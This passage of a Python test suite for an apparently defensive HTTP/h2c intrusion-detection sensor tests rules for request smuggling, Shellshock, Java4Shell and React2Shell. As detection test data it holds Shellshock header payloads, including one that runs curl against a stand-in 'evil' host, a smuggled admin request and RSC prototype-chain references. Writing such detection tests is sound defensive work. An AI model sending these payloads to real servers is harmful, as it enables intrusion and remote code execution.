    st = hw.H2ConnectionState("f")
    block = (encode_literal(b":scheme", b"http") +
             encode_literal(b":path", b"/gnmi.gNMI/Subscribe") +
             encode_literal(b"content-type", b"application/grpc") +
             encode_literal(b"te", b"x"))
    out = st.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, block)],
                  from_client=True, now=0.0)
    check("064: bad te fires", "HTTP-064" in codes(out))
    got60 = [x for x in out if x.code == "HTTP-060"]
    check("060: h2c posture reported", bool(got60))
    check("060: gNMI path raises severity to warn",
          got60 and got60[0].severity == hw.WARN)

    st2 = hw.H2ConnectionState("g")
    ok = (encode_literal(b":scheme", b"http") +
          encode_literal(b":path", b"/pkg.Svc/M") +
          encode_literal(b"content-type", b"application/grpc") +
          encode_literal(b"te", b"trailers"))
    out2 = st2.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, ok)],
                    from_client=True, now=0.0)
    check("064: te: trailers silent", "HTTP-064" not in codes(out2))
    got60b = [x for x in out2 if x.code == "HTTP-060"]
    check("060: non-gNMI path stays info",
          got60b and got60b[0].severity == hw.INFO)

    st3 = hw.H2ConnectionState("h")
    bad_scheme = (encode_literal(b":scheme", b"ftp") +
                  encode_literal(b"content-type", b"application/grpc") +
                  encode_literal(b"te", b"trailers"))
    out3 = st3.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                                bad_scheme)], from_client=True, now=0.0)
    check("064: bad :scheme fires", "HTTP-064" in codes(out3))

    st4 = hw.H2ConnectionState("i")
    creds = (encode_literal(b":path", b"/gnmi.gNMI/Get") +
             encode_literal(b"content-type", b"application/grpc") +
             encode_literal(b"te", b"trailers") +
             encode_literal(b"username", b"admin") +
             encode_literal(b"password", b"s3cr3t"))
    out4 = st4.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                                creds)], from_client=True, now=0.0)
    got65 = [x for x in out4 if x.code == "HTTP-065"]
    check("065: gRPC metadata credentials fire", bool(got65))
    check("065: password not echoed",
          "s3cr3t" not in str([x.to_dict() for x in out4]))
    check("065: credential hashed",
          got65 and got65[0].evidence["credential"].startswith("sha256:"))

    st5 = hw.H2ConnectionState("j")
    nocred = (encode_literal(b":path", b"/pkg.Svc/M") +
              encode_literal(b"content-type", b"application/grpc") +
              encode_literal(b"te", b"trailers"))
    out5 = st5.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                                nocred)], from_client=True, now=0.0)
    check("065: ordinary gRPC call silent", "HTTP-065" not in codes(out5))


# ===========================================================================
# flow engine
# ===========================================================================
def test_classification_and_flow():
    w = hw.HttpWatch()
    out = w.feed("f1", "10.0.0.1", "10.0.0.2", 80,
                 b"GET /x?password=zz HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
    check("flow: http1 classified", w.flows["f1"].protocol == "http1")
    check("flow: finding surfaced through feed", "HTTP-044" in codes(out))

    w2 = hw.HttpWatch()
    w2.feed("f2", "10.0.0.1", "10.0.0.2", 50051, hw.H2_PREFACE, True, now=1.0)
    check("flow: h2c preface classified", w2.flows["f2"].protocol == "h2c")
    check("flow: preface consumed", bytes(w2.flows["f2"].c2s.buf) == b"")

    # port-agnostic: h2c on 80 is still h2c
    w3 = hw.HttpWatch()
    w3.feed("f3", "10.0.0.1", "10.0.0.2", 80, hw.H2_PREFACE, True, now=1.0)
    check("flow: h2c on port 80 detected (port-agnostic)",
          w3.flows["f3"].protocol == "h2c")

    # non-HTTP traffic is dropped, not buffered forever
    w4 = hw.HttpWatch()
    w4.feed("f4", "10.0.0.1", "10.0.0.2", 80, b"\x16\x03\x01" * 30000, True, now=1.0)
    check("flow: non-HTTP buffer dropped", len(w4.flows["f4"].c2s.buf) == 0)
    check("flow: non-HTTP stays unclassified", w4.flows["f4"].protocol is None)

    # a split preface must not be mistaken for HTTP/1
    w5 = hw.HttpWatch()
    w5.feed("f5", "10.0.0.1", "10.0.0.2", 80, hw.H2_PREFACE[:8], True, now=1.0)
    check("flow: partial preface held", w5.flows["f5"].protocol is None)
    w5.feed("f5", "10.0.0.1", "10.0.0.2", 80, hw.H2_PREFACE[8:], True, now=1.0)
    check("flow: preface completed across segments",
          w5.flows["f5"].protocol == "h2c")


def test_segmented_delivery():
    """A message split across TCP segments must parse identically."""
    raw = (b"POST /x HTTP/1.1\r\nHost: a\r\n"
           b"Range: bytes=0-18446744073709551615\r\n\r\n")
    whole = hw.HttpWatch()
    a = whole.feed("w", "1.1.1.1", "2.2.2.2", 80, raw, True, now=1.0)
    split = hw.HttpWatch()
    b = []
    for i in range(0, len(raw), 7):
        b += split.feed("s", "1.1.1.1", "2.2.2.2", 80, raw[i:i + 7], True, now=1.0)
    check("reassembly: byte-split delivery gives the same codes",
          sorted(codes(a)) == sorted(codes(b)))
    check("reassembly: finding still present", "HTTP-020" in codes(b))


def test_no_duplicate_analysis():
    """A head must be analysed once, not once per arriving segment.

    Regression: the first build re-ran every rule on each segment while a
    body was still arriving, so one slow POST reported the same finding
    dozens of times. No whole-message test could show it.
    """
    w = hw.HttpWatch()
    head = (b"POST /x HTTP/1.1\r\nHost: a\r\nContent-Type: "
            b"application/x-www-form-urlencoded\r\n"
            b"Content-Length: 26\r\n\r\n")
    out = w.feed("d", "1.1.1.1", "2.2.2.2", 80, head, True, now=1.0)
    for ch in b"user=admin&password=s3cr3t":
        out += w.feed("d", "1.1.1.1", "2.2.2.2", 80, bytes([ch]), True, now=1.0)
    check("dedupe: form password reported exactly once",
          codes(out).count("HTTP-041") == 1)
    check("dedupe: no finding repeated",
          len(codes(out)) == len(set(codes(out))))


def test_ambiguity_window():
    """Both framings must be observable at the same moment.

    Regression: the chunked terminator arrives before the bytes the
    Content-Length framer still claims, so consuming the message at the
    terminator threw away the smuggled bytes and HTTP-009 was lost under
    fine-grained delivery. Found by the scapy cross-check, pinned here.
    """
    smuggled = b"GET /admin HTTP/1.1\r\nHost: a\r\n\r\n"
    body = b"0\r\n\r\n" + smuggled
    raw = (b"POST /x HTTP/1.1\r\nHost: a\r\nContent-Length: " +
           str(len(body)).encode() + b"\r\nTransfer-Encoding: chunked\r\n\r\n" +
           body)

    def deliver(step):
        w = hw.HttpWatch()
        out = []
        for i in range(0, len(raw), step):
            out += w.feed("w", "1.1.1.1", "2.2.2.2", 80, raw[i:i + step],
                          True, now=1.0)
        return codes(out)

    for step in (1, 3, 17, 64, len(raw)):
        check(f"window: HTTP-009 survives {step}-byte segments",
              "HTTP-009" in deliver(step))

    # A Content-Length far past the chunked terminator is bogus, not a
    # window to wait in: the flow must not stall.
    big = (b"POST /x HTTP/1.1\r\nHost: a\r\nContent-Length: 99999999\r\n"
           b"Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n")
    w = hw.HttpWatch()
    out = w.feed("big", "1.1.1.1", "2.2.2.2", 80, big, True, now=1.0)
    check("window: bogus oversized CL does not stall the flow",
          "HTTP-001" in codes(out))
    check("window: bogus CL consumed at the chunked terminator",
          len(w.flows["big"].c2s.buf) == 0)


def test_incomplete_body_still_reports_grammar():
    """An attacker who never finishes the body must still be reported.

    Regression found by the live lab: a chunk-size overflow with no
    terminating chunk was never analysed, because analysis waited for a
    complete message. The grammar violation is visible the moment the chunk
    line is read and waiting changes nothing.
    """
    w = hw.HttpWatch()
    raw = (b"POST /x HTTP/1.1\r\nHost: v\r\nTransfer-Encoding: chunked\r\n\r\n"
           + b"f" * 17 + b"\r\nA")
    out = w.feed("i", "1.1.1.1", "2.2.2.2", 80, raw, True, now=1.0)
    check("incomplete: chunk size overflow reported without a terminator",
          "HTTP-004" in codes(out))
    rest = w.feed("i", "1.1.1.1", "2.2.2.2", 80, b"\r\n0\r\n\r\n", True, now=1.0)
    check("incomplete: not reported a second time when the body lands",
          "HTTP-004" not in codes(rest))

    w2 = hw.HttpWatch()
    # the chunk LINE must be terminated before its extension can be read;
    # an unterminated line is not yet evidence of anything
    raw2 = (b"POST /x HTTP/1.1\r\nHost: v\r\nTransfer-Encoding: chunked\r\n\r\n"
            b'1;ext="val\r\nX\r\n')
    out2 = w2.feed("j", "1.1.1.1", "2.2.2.2", 80, raw2, True, now=1.0)
    check("incomplete: unclosed chunk extension reported early",
          "HTTP-005" in codes(out2))

    # a well-formed partial body must stay silent: arriving slowly is not
    # a defect
    w3 = hw.HttpWatch()
    raw3 = (b"POST /x HTTP/1.1\r\nHost: v\r\nTransfer-Encoding: chunked\r\n\r\n"
            b"4\r\nWik")
    out3 = w3.feed("k", "1.1.1.1", "2.2.2.2", 80, raw3, True, now=1.0)
    check("incomplete: a clean partial chunked body stays silent",
          not codes(out3))


def test_pipelined_requests():
    w = hw.HttpWatch()
    two = (b"GET /a HTTP/1.1\r\nHost: a\r\nContent-Length: 0\r\n\r\n"
           b"TRACE /b HTTP/1.1\r\nHost: a\r\nContent-Length: 0\r\n\r\n")
    out = w.feed("p", "1.1.1.1", "2.2.2.2", 80, two, True, now=1.0)
    check("pipelining: second message parsed", "HTTP-045" in codes(out))
    check("pipelining: buffer drained", len(w.flows["p"].c2s.buf) == 0)


def test_h2c_upgrade():
    w = hw.HttpWatch()
    w.feed("u", "1.1.1.1", "2.2.2.2", 80,
           b"GET / HTTP/1.1\r\nHost: a\r\nUpgrade: h2c\r\n"
           b"Connection: Upgrade, HTTP2-Settings\r\nHTTP2-Settings: AAMAAABk\r\n\r\n",
           True, now=1.0)
    w.feed("u", "1.1.1.1", "2.2.2.2", 80,
           b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: h2c\r\n"
           b"Connection: Upgrade\r\n\r\n", False, now=1.0)
    check("h2c upgrade: flow handed to the Tier D parser",
          w.flows["u"].protocol == "h2c")
    check("h2c upgrade: h2 state created", w.flows["u"].h2 is not None)


def test_midstream_join():
    w = hw.HttpWatch()
    w.feed("m", "1.1.1.1", "2.2.2.2", 50051, hw.H2_PREFACE, True, now=1.0)
    w.join_midstream("m")
    st = w.flows["m"].h2
    check("midstream: connection marked unsynced", st.synced is False)
    check("midstream: client decoder unsynced", st.dec_client.synced is False)
    out = st.feed([hw.H2Frame(0, hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1,
                              b"\xff\xff\xff")], from_client=True, now=1.0)
    check("midstream: header-content rules skipped, nothing guessed",
          "HTTP-063" not in codes(out) and "HTTP-064" not in codes(out))


def test_flow_expiry():
    w = hw.HttpWatch()
    w.feed("e", "1.1.1.1", "2.2.2.2", 80, b"GET / HTTP/1.1\r\nHost: a\r\n\r\n",
           True, now=1.0)
    w.expire(now=1.0 + hw.FLOW_IDLE_TIMEOUT - 1)
    check("expiry: live flow kept", "e" in w.flows)
    w.expire(now=1.0 + hw.FLOW_IDLE_TIMEOUT + 1)
    check("expiry: idle flow reaped", "e" not in w.flows)


# ===========================================================================
# registry integrity
# ===========================================================================
def test_state_is_reaped_without_being_asked():
    """A long-running sensor must not grow a Flow per connection forever.

    expire() existed from the start and nothing ever called it. Found while
    adding the HTTP-048 dedup table, which would have inherited the same
    leak. feed() now reaps on a timer, so every entry point gets it.
    """
    w = hw.HttpWatch()
    req = b"GET / HTTP/1.1\r\nHost: a\r\n\r\n"
    for i in range(50):
        w.feed(f"flow{i}", "10.0.0.1", "10.0.0.2", 80, req, True, now=1.0)
    check("expiry: flows accumulate while they are live", len(w.flows) == 50)
    # one packet, long after everything else went quiet
    w.feed("late", "10.0.0.1", "10.0.0.2", 80, req, True,
           now=1.0 + hw.FLOW_IDLE_TIMEOUT + hw.EXPIRE_INTERVAL + 1)
    check("expiry: idle flows reaped by feed() with no caller doing it",
          len(w.flows) == 1 and "late" in w.flows)

    # and the dedup table is reaped on the same timer
    w2 = hw.HttpWatch()
    leak = (b"HTTP/1.1 200 OK\r\nSet-Cookie: PHPSESSID=" + b"A" * 5000 +
            b"\r\nContent-Length: 0\r\n\r\n")
    for i in range(20):
        w2.feed(f"d{i}", "10.0.0.1", f"10.9.9.{i}", 80,
                b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True, now=1.0)
        w2.feed(f"d{i}", "10.0.0.1", f"10.9.9.{i}", 80, leak, False, now=1.0)
    check("expiry: a dedup entry per server while they are live",
          len(w2.leak_dedup._state) == 20)
    w2.feed("later", "10.0.0.1", "10.9.9.99", 80,
            b"GET / HTTP/1.1\r\nHost: a\r\n\r\n", True,
            now=1.0 + hw.PHP_DEDUP_WINDOW * 2 + 1)
    check("expiry: stale dedup entries reaped too",
          len(w2.leak_dedup._state) == 0)

    # reaping must not cost a finding on a flow that is still active
    w3 = hw.HttpWatch()
    for t in (1.0, 100.0, 200.0, 300.0):
        w3.feed("live", "10.0.0.1", "10.0.0.2", 80, req, True, now=t)
    check("expiry: an active flow survives every reap", "live" in w3.flows)


# ===========================================================================
# Tier E: HTTP-080 Shellshock, HTTP-081 Java4Shell
# ===========================================================================
def ereq(headers, line=b"GET /cgi-bin/x.sh HTTP/1.1"):
    return line + b"\r\n" + headers + b"\r\n"


def test_http_080_shellshock():
    # The load-bearing claim, measured on bash 5.2.21 through the patch-27
    # BASH_FUNC_name%% import path (same STREQN check in variables.c). The
    # table is pinned here so a relaxed prefix cannot pass quietly.
    # Two things have to be kept apart, and the measurement shows why.
    # The PREFIX CHECK is STREQN("() {", value, 4) and is all this rule
    # keys on. A successful IMPORT additionally needs the body after the
    # prefix to parse as a function. '() {echo X; }' passes the prefix and
    # fails the parse, so bash does not import it - but a header value
    # beginning with those four bytes still has no legitimate form, and an
    # attacker sending a malformed body is still attempting Shellshock. The
    # rule therefore fires on the prefix, which is the part with no
    # latitude, and does not try to predict the parse.
    PREFIX_PRESENT = [
        b"() { echo X; }",                  # imports on bash 5.2.21
        b"() { echo X;}",                   # imports
        b"() { :;}; /bin/id",               # imports
        b"() { _; } >_[$($())] { echo X; }",  # the 6278 shape
        b"() {echo X; }",                   # prefix yes, body fails to parse
    ]
    PREFIX_ABSENT = [
        b"(){ echo X; }",                   # no space: prefix differs
        b"()  { echo X; }",                 # two spaces: prefix differs
        b"(] { echo X; }",
        b"(){:;};echo",
        b"{ echo X; }",
        b"() ( echo X )",
        b"()",
        b"(",
    ]
    for value in PREFIX_PRESENT:
        out = run1(ereq(b"Host: v\r\nUser-Agent: " + value + b"\r\n"))
        check(f"HTTP-080: fires when the prefix is present {value[:18]!r}",
              "HTTP-080" in codes(out))
    for value in PREFIX_ABSENT:
        out = run1(ereq(b"Host: v\r\nUser-Agent: " + value + b"\r\n"))
        check(f"HTTP-080: silent when the prefix differs {value[:18]!r}",
              "HTTP-080" not in codes(out))

    # Leading OWS is a POSITIVE, not a negative, and the reason is the
    # layering. In a shell, ' () { ...' does not import: the value starts
    # with a space. Over HTTP that space is OWS, which RFC 9110 excludes
    # from the field value, so what CGI puts in HTTP_USER_AGENT begins at
    # the parenthesis and does import. Trimming first is mirroring the
    # server, not being lax.
    out = run1(ereq(b"Host: v\r\nUser-Agent:  () { :;}; id\r\n"))
    check("HTTP-080: leading OWS is stripped by the server, so it fires",
          "HTTP-080" in codes(out))

    # CGI exports every header, so the rule is scoped to every header.
    for field in (b"User-Agent", b"Cookie", b"Referer", b"X-Custom-Thing",
                  b"Accept-Language", b"From"):
        out = run1(ereq(b"Host: v\r\n" + field + b": () { :;}; id\r\n"))
        check(f"HTTP-080: covers {field.decode()}", "HTTP-080" in codes(out))

    # OWS is trimmed before the prefix test (RFC 9110 5.1).
    out = run1(ereq(b"Host: v\r\nUser-Agent:  \t () { :;}; id\r\n"))
    check("HTTP-080: leading OWS trimmed before the prefix test",
          "HTTP-080" in codes(out))

    # obs-fold: a fold is a way to split the prefix over two lines, so the
    # value is unfolded first - and the fold is still reported separately.
    out = run1(ereq(b"Host: v\r\nX-A: ()\r\n { :;}; id\r\n"))
    check("HTTP-080: fires on a prefix split across an obs-fold",
          "HTTP-080" in codes(out))
    check("HTTP-080: the fold is still reported as HTTP-008",
          "HTTP-008" in codes(out))
    f = [x for x in out if x.code == "HTTP-080"][0]
    check("HTTP-080: records that the value arrived folded",
          f.evidence["obs_folded"] is True)

    # The field-based entry point is what the h2c path uses, and it does
    # its own OWS trim because an HPACK value arrives without going through
    # parse_message. Tested directly, since parse_message would otherwise
    # hide whether the trim is there at all.
    for value in (b" () { :;}; id", b"\t() { :;}; id", b"  () { :;}; id"):
        got = hw.check_shellshock_fields([(b"user-agent", value)])
        check(f"HTTP-080: the field-level OWS trim handles {value[:6]!r}",
              len(got) == 1)
    check("HTTP-080: and an untrimmed non-prefix value still does not fire",
          not hw.check_shellshock_fields([(b"user-agent", b" (){ :;}; id")]))

    # mid-value is not a finding: bash imports on the prefix only
    out = run1(ereq(b"Host: v\r\nUser-Agent: Mozilla () { :;}; id\r\n"))
    check("HTTP-080: silent when the prefix is mid-value",
          "HTTP-080" not in codes(out))

    # a real browser and curl corpus
    for ua in (b"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, "
               b"like Gecko) Chrome/141.0 Safari/537.36",
               b"curl/8.5.0", b"Wget/1.21.4", b"python-requests/2.32.3",
               b"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)"):
        out = run1(ereq(b"Host: v\r\nUser-Agent: " + ua + b"\r\n"))
        check(f"HTTP-080: silent on {ua[:18].decode()!r}",
              "HTTP-080" not in codes(out))
    for value in (b'{"a": [1,2], "b": "() {"}', b"(a) { b }", b"() [ x ]",
                  b"f() { return 1; }", b"a=() { x"):
        out = run1(ereq(b"Host: v\r\nX-Meta: " + value + b"\r\n"))
        check(f"HTTP-080: silent on benign {value[:14]!r}",
              "HTTP-080" not in codes(out))

    # variant marker, and the payload gate
    out = run1(ereq(b"Host: v\r\nX-A: () { _; } >_[$($())] { id; }\r\n"))
    f = [x for x in out if x.code == "HTTP-080"][0]
    check("HTTP-080: 6278 shape recorded as a variant",
          f.evidence["variant"] == "6278_redir_shape")
    out = run1(ereq(b"Host: v\r\nX-A: () { :;}; curl http://evil/x\r\n"))
    f = [x for x in out if x.code == "HTTP-080"][0]
    check("HTTP-080: attack payload NOT logged by default",
          "payload" not in f.evidence and "evil" not in repr(f.evidence))
    check("HTTP-080: a digest is carried instead",
          f.evidence["value_digest"].startswith("sha256:"))
    msg = hw.parse_message(ereq(b"Host: v\r\nX-A: () { :;}; curl http://evil/x\r\n"),
                           "request")
    opted = hw.analyse_http1_message(
        msg, b"", cfg=hw.WatchConfig(log_attack_payload=True))
    f2 = [x for x in opted if x.code == "HTTP-080"][0]
    check("HTTP-080: payload appears only when explicitly opted in",
          "payload" in f2.evidence and "evil" in f2.evidence["payload"])


def test_http_081_java4shell():
    def auth(creds, scheme=b"Basic", field=b"Authorization"):
        return ereq(b"Host: v\r\n" + field + b": " + scheme + b" " + creds + b"\r\n")

    # Every published tail shape, after a whole 64-byte block and after the
    # 128 JDK 17 needs.
    for block in (64, 128):
        for tail in (b"=", b"==", b"X=", b"X==", b"XY=", b"==="):
            out = run1(auth(b"A" * block + tail))
            check(f"HTTP-081: fires on {block}+{tail.decode()!r}",
                  "HTTP-081" in codes(out))

    # Both sides of the length boundary.
    check("HTTP-081: the floor is the intrinsic block size",
          hw.JAVA4SHELL_MIN_CORE == 64)
    # Both sides of the floor, with a value that genuinely violates the
    # padding rules on each side - otherwise the case says nothing about
    # the floor, which is how a dropped floor escaped the bite tier.
    for core in (1, 8, 32, 62, 63):
        value = b"A" * core + b"="        # core not a multiple of 4 - 1
        info = hw.base64_padding_violations(value)
        if not info["violations"]:
            value = b"A" * core + b"=="   # make sure it does violate
            info = hw.base64_padding_violations(value)
        check(f"HTTP-081: the {core}-char probe really is malformed",
              bool(info["violations"]))
        check(f"HTTP-081: silent at core length {core}, below the floor",
              "HTTP-081" not in codes(run1(auth(value))))
    out = run1(auth(b"A" * 64 + b"="))
    check("HTTP-081: fires at the floor", "HTTP-081" in codes(out))
    out = run1(auth(b"A" * 65 + b"="))
    check("HTTP-081: fires above the floor", "HTTP-081" in codes(out))

    # RFC 4648 negatives: a valid encoding is never flagged, at any length.
    import base64 as _b64
    for n in range(1, 400, 7):
        enc = _b64.b64encode(b"u" * n)
        out = run1(auth(enc))
        if "HTTP-081" in codes(out):
            check(f"HTTP-081: silent on a valid encoding of {n} bytes", False)
            break
    else:
        check("HTTP-081: silent on every valid encoding from 1 to 400 bytes",
              True)
    # unpadded Base64 is legitimate at ANY length and carries no '='
    for n in (64, 65, 100, 1024):
        out = run1(auth(b"A" * n))
        check(f"HTTP-081: silent on unpadded Base64 of {n} chars",
              "HTTP-081" not in codes(out))
    # a length that IS a multiple of four with a legal trailing run
    out = run1(auth(b"A" * 66 + b"=="))
    check("HTTP-081: silent when length is a multiple of 4 and padding legal",
          "HTTP-081" not in codes(out))

    # base64url characters are a client bug, not the trigger shape
    out = run1(auth(b"A" * 62 + b"-_" + b"="))
    check("HTTP-081: silent on base64url characters",
          "HTTP-081" not in codes(out))
    out = run1(auth(b"A" * 64 + b"!" + b"="))
    check("HTTP-081: silent on characters outside the alphabet",
          "HTTP-081" not in codes(out))

    # scheme scope: RFC 7617 Basic and RFC 4559 Negotiate, case-insensitive
    for scheme in (b"Basic", b"basic", b"BASIC", b"BaSiC", b"Negotiate",
                   b"negotiate"):
        out = run1(auth(b"A" * 64 + b"=", scheme=scheme))
        check(f"HTTP-081: covers scheme {scheme.decode()}",
              "HTTP-081" in codes(out))
    for scheme in (b"Bearer", b"Digest", b"NTLM", b"AWS4-HMAC-SHA256"):
        out = run1(auth(b"A" * 64 + b"=", scheme=scheme))
        check(f"HTTP-081: out of scope for {scheme.decode()}",
              "HTTP-081" not in codes(out))
    out = run1(auth(b"A" * 64 + b"=", field=b"Proxy-Authorization"))
    check("HTTP-081: covers Proxy-Authorization", "HTTP-081" in codes(out))
    out = run1(auth(b"A" * 64 + b"=", field=b"X-Authorization"))
    check("HTTP-081: does not cover an unrelated header",
          "HTTP-081" not in codes(out))

    # violation classification, and the evidence discipline
    out = run1(auth(b"A" * 64 + b"="))
    f = [x for x in out if x.code == "HTTP-081"][0]
    check("HTTP-081: a non-multiple-of-4 length is classified",
          "len_mod4" in f.evidence["violations"])
    out = run1(auth(b"A" * 64 + b"===="))
    f = [x for x in out if x.code == "HTTP-081"][0]
    check("HTTP-081: an over-long padding run is classified",
          "pad_run" in f.evidence["violations"])
    out = run1(auth(b"A" * 32 + b"=" + b"A" * 31 + b"AAA="))
    f = [x for x in out if x.code == "HTTP-081"][0]
    check("HTTP-081: an inner '=' is classified",
          "inner_pad" in f.evidence["violations"])
    secret = b"c3VwZXJzZWNyZXRjcmVkZW50aWFs" + b"A" * 40 + b"="
    out = run1(auth(secret))
    f = [x for x in out if x.code == "HTTP-081"][0]
    check("HTTP-081: the credentials value is never logged",
          secret.decode() not in repr(f.evidence)
          and secret[:12].decode() not in repr(f.evidence))
    check("HTTP-081: a digest is carried instead",
          f.evidence["value_digest"] == hw.redact(secret))
    check("HTTP-081: says trigger-shaped, never vulnerable",
          "not on the wire" in f.evidence["note"]
          and "Trigger-shaped" in f.evidence["note"])


# ===========================================================================
# Tier F: HTTP-082 React2Shell, HTTP-083 Spring4Shell
# ===========================================================================
# Real encodeReply output, react-server-dom-webpack 19.0.0 / 19.0.1 /
# 19.1.1 / 19.1.2 / 19.2.0 / 19.2.1 (affected AND patched releases).
# Captured 2026-11-22. Every one of these must stay silent: a
# legitimate encoder emits no property-path reference, which is the
# whole basis of HTTP-082.
RSC_NEGATIVE_CORPUS = [
    ('primitives', '<string>', '[1,"two",true,null,"$-0",1e+308]'),
    ('nested-object', '<string>', '{"user":{"address":{"city":"Brooklyn","zip":"11235"}}}'),
    ('array-of-objects', '<string>', '[{"id":1,"name":"a"},{"id":2,"name":"b"}]'),
    ('own-key-constructor', '<string>', '{"constructor":"not a function","other":1}'),
    ('own-key-prototype', '<string>', '{"prototype":"plain string"}'),
    ('own-key-then', '<string>', '{"then":"a string called then"}'),
    ('own-key-proto-json', '<string>', '{"__proto__":{"x":1},"safe":2}'),
    ('nested-own-keys', '<string>', '{"a":{"constructor":{"prototype":{"then":"deep"}}}}'),
    ('map', '1', '[["k1","v1"],["constructor","v2"]]'),
    ('set', '1', '["a","constructor","then"]'),
    ('date', '<string>', '"$D2026-11-22T22:00:00.000Z"'),
    ('bigint', '<string>', '["$n1","$n123456789012345678901234567890"]'),
    ('specials', '<string>', '["$NaN","$Infinity","$-Infinity","$undefined"]'),
    ('typed-array', '0', '"$o1"'),
    ('circular', '<string>', '{"name":"circular","self":"$0"}'),
    ('formdata', '1_field', 'value'),
    ('blob', '0', '"$B1"'),
    ('deep-nest', '<string>', '{"next":{"i":0,"next":{"i":1,"next":{"i":2,"next":{"i":3,"next":{"i":4,"next":{"i":5,"next":{"i":6,"next":{"i":7,"next":{"i":8,"next":{"i":9,"next":{"i":10,"next":{"i":11,"next":{"i":12,"next":{"i":13,"next":{"i":14,"nex'),
    ('long-strings', '<string>', '["xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx'),
    ('escapes', '<string>', '["$$1","$$@0","$$B0","$$1:a:b","literal $ dollar"]'),
    ('promise', '0', '"$@1"'),
    ('dates-many', '<string>', '["$D1970-01-01T00:00:00.000Z","$D2026-11-22T22:00:00.000Z","$D2001-09-09T01:46:40.000Z"]'),
    ('date-in-object', '<string>', '{"created":"$D2026-06-01T12:34:56.789Z","by":"solarflere"}'),
    ('async-iterable', '0', '"$x1"'),
    ('url-and-colons', '<string>', '["https://example.com:8443/a:b","time 12:34:56","a:b:c"]'),
    ('server-reference', '1', '{"id":"abc123#default","bound":null}'),
]


# The published chain shapes, as path references. These are detection
# signatures, not a working chain: no module loader, no bound arguments and
# no command are present or needed - the path traversal is the finding.
RSC_CHAINS = {
    "proto_then": b'["$1:__proto__:then"]',
    "constructor_twice": b'["$1:constructor:constructor"]',
    # Trend Micro: the minimum viable chain needs neither __proto__ nor
    # prototype, and has only ONE constructor segment. A rule written as
    # "__proto__ or prototype, or constructor twice" misses exactly this.
    "then_constructor": b'["$1:then:constructor"]',
}

RSC_BOUNDARY = b"----WebKitFormBoundary7MA4YWxkTrZu0gW"


def rsc_request(fields, boundary=RSC_BOUNDARY, header=b"Next-Action: 7f3abc",
                eol=b"\r\n", preamble=b"", charset=None, close=True,
                chunked=False, ctype=None, method=b"POST"):
    body = preamble
    for name, value in fields:
        ct = (b"Content-Type: text/plain; charset=" + charset + eol
              ) if charset else b""
        body += (b"--" + boundary + eol +
                 b'Content-Disposition: form-data; name="' + name + b'"' + eol
                 + ct + eol + value + eol)
    if close:
        body += b"--" + boundary + b"--" + eol
    head = (method + b" /dashboard HTTP/1.1\r\nHost: app\r\n" + header
            + b"\r\n" + (ctype or
            b"Content-Type: multipart/form-data; boundary=" + boundary) + b"\r\n")
    if chunked:
        head += b"Transfer-Encoding: chunked\r\n\r\n"
        body = b"%x\r\n" % len(body) + body + b"\r\n0\r\n\r\n"
    else:
        head += b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
    return head + body


def test_http_082_negative_corpus():
    """The zero-FP proof, built from real encoders rather than asserted."""
    fired = []
    for label, key, value in RSC_NEGATIVE_CORPUS:
        name = b"0" if key == "<string>" else key.encode()
        out = run1(rsc_request([(name, value.encode())]))
        if "HTTP-082" in codes(out):
            fired.append(label)
    check("HTTP-082: silent on the whole measured encodeReply corpus",
          not fired)
    check("HTTP-082: the corpus is the measured one",
          len(RSC_NEGATIVE_CORPUS) >= 24)
    # the two cases that decided the rule's shape
    dates = [v for _, _, v in RSC_NEGATIVE_CORPUS if "$D" in v]
    check("HTTP-082: the corpus contains a Date reference, which has colons",
          any(":" in v for v in dates))
    esc = [v for _, _, v in RSC_NEGATIVE_CORPUS if "$$" in v]
    check("HTTP-082: the corpus contains a $$-escaped user string",
          bool(esc))
    # and the specific thing that escape protects: a user string that LOOKS
    # like a path reference reaches the wire doubled, so it cannot match.
    out = run1(rsc_request([(b"0", b'["$$1:then:constructor"]')]))
    check("HTTP-082: a $$-escaped user string is not a reference",
          "HTTP-082" not in codes(out))
    # own keys that share a name with an inherited property
    for key in (b"constructor", b"prototype", b"then", b"__proto__"):
        out = run1(rsc_request([(b"0", b'{"' + key + b'":"a plain value"}')]))
        check(f"HTTP-082: silent on an own key named {key.decode()}",
              "HTTP-082" not in codes(out))
    # ordinary strings full of colons
    for value in (b'["https://example.com:8443/a:b"]', b'["12:34:56"]',
                  b'["a:b:c"]', b'{"t":"2026-11-22T22:00:00Z"}'):
        out = run1(rsc_request([(b"0", value)]))
        check(f"HTTP-082: silent on colon-bearing data {value[:20]!r}",
              "HTTP-082" not in codes(out))
    # a non-RSC request is not even gated in
    out = run1(rsc_request([(b"x", b'["$1:then:constructor"]')],
                           header=b"X-Nothing: 1"))
    check("HTTP-082: a non-numbered field with no RSC header is not gated in",
          "HTTP-082" not in codes(out))
    out = run1(rsc_request([(b"0", RSC_CHAINS["then_constructor"])],
                           method=b"GET"))
    check("HTTP-082: GET is out of scope", "HTTP-082" not in codes(out))


def test_http_082_positives_and_evasions():
    for label, payload in RSC_CHAINS.items():
        out = run1(rsc_request([(b"0", payload)]))
        check(f"HTTP-082: fires on the {label} chain", "HTTP-082" in codes(out))
    # Every documented evasion flag, against the minimum viable chain.
    pay = RSC_CHAINS["then_constructor"]
    variants = {
        "lf_only": dict(eol=b"\n"),
